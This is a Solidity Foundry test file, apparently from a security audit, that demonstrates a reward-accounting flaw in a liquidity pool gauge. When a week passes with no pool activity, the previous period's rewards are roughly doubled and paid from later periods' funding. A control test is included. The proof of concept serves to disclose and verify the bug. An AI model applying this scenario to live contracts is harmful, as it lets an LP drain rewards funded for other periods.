// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;

import {ScoutBase} from "./ScoutBase.sol";
import {console2} from "forge-std/console2.sol";

/// REVIEW-B H1: if no pool call advances the period during a whole week k, the next advance (in week k+1) records
/// periods[k-1].endSecondsPerLiquidityPeriodX128 extrapolated to the start of week k+1 (Oracle.newPeriod uses the NEW
/// period). Period k-1 is then credited two weeks of seconds-per-liquidity, so every in-range LP's reward for k-1 is
/// doubled and the sum of claims exceeds the funded supply (paid out of other periods' funds).
contract IdleWeekTest is ScoutBase {
    uint256 internal idA;
    uint256 internal idB;
    uint256 internal idX;
    uint256 internal p1;

    function _scenario(bool someoneAdvancesInIdleWeek) internal {
        // three equal in-range NFP LPs in period P0
        (idA,) = mintNfp(alice, -600, 600, 1e20, 1e20);
        (idB,) = mintNfp(bob, -600, 600, 1e20, 1e20);
        (idX,) = mintNfp(attacker, -600, 600, 1e20, 1e20);

        // period P1: voter-style notify (advances the pool period) funds 1000 emissions
        warpToNextPeriod(1);
        p1 = currentPeriod();
        notifyEmissions(1000e18);

        // period P2: idle week (no swap / mint / burn / notify), unless someone calls the public advance
        warpToNextPeriod(1 hours);
        if (someoneAdvancesInIdleWeek) pool._advancePeriod();

        // period P3: emissions for P3 are funded (this also advances the pool period)
        warpToNextPeriod(1 hours);
        notifyEmissions(1000e18);
    }

    function _claimP1(address who, uint256 id) internal returns (uint256 got) {
        uint256 b = emissions.balanceOf(who);
        vm.prank(who);
        gauge.getPeriodReward(p1, tokenList1(address(emissions)), id, who);
        got = emissions.balanceOf(who) - b;
    }

    function test_idleWeekInflatesPreviousPeriod() public {
        _scenario(false);
        (,,, uint160 endP1) = pool.periods(p1);
        console2.log("periods[P1].end recorded", uint256(endP1));
        uint256 gx = _claimP1(attacker, idX);
        uint256 ga = _claimP1(alice, idA);
        uint256 gb = _claimP1(bob, idB);
        console2.log("attacker P1 reward", gx);
        console2.log("alice    P1 reward", ga);
        console2.log("bob      P1 reward", gb);
        uint256 total = gx + ga + gb;
        console2.log("total paid for P1", total);
        console2.log("funded for P1", gauge.tokenTotalSupplyByPeriod(p1, address(emissions)));
        console2.log("gauge emissions left (P3 funded 1000e18)", emissions.balanceOf(address(gauge)));
        // fair share is ~1/3 each; observed ~2/3 each
        assertGt(gx, 600e18, "attacker share inflated");
        assertGt(total, gauge.tokenTotalSupplyByPeriod(p1, address(emissions)), "P1 claims exceed P1 funding");
        assertLt(emissions.balanceOf(address(gauge)), 1000e18, "P3 funds were used to pay P1");
    }

    function test_control_advanceInIdleWeek() public {
        _scenario(true);
        uint256 gx = _claimP1(attacker, idX);
        uint256 ga = _claimP1(alice, idA);
        uint256 gb = _claimP1(bob, idB);
        console2.log("control attacker", gx);
        console2.log("control alice", ga);
        console2.log("control bob", gb);
        assertApproxEqRel(gx, uint256(1000e18) / 3, 0.01e18);
        assertLe(gx + ga + gb, 1000e18);
    }
}
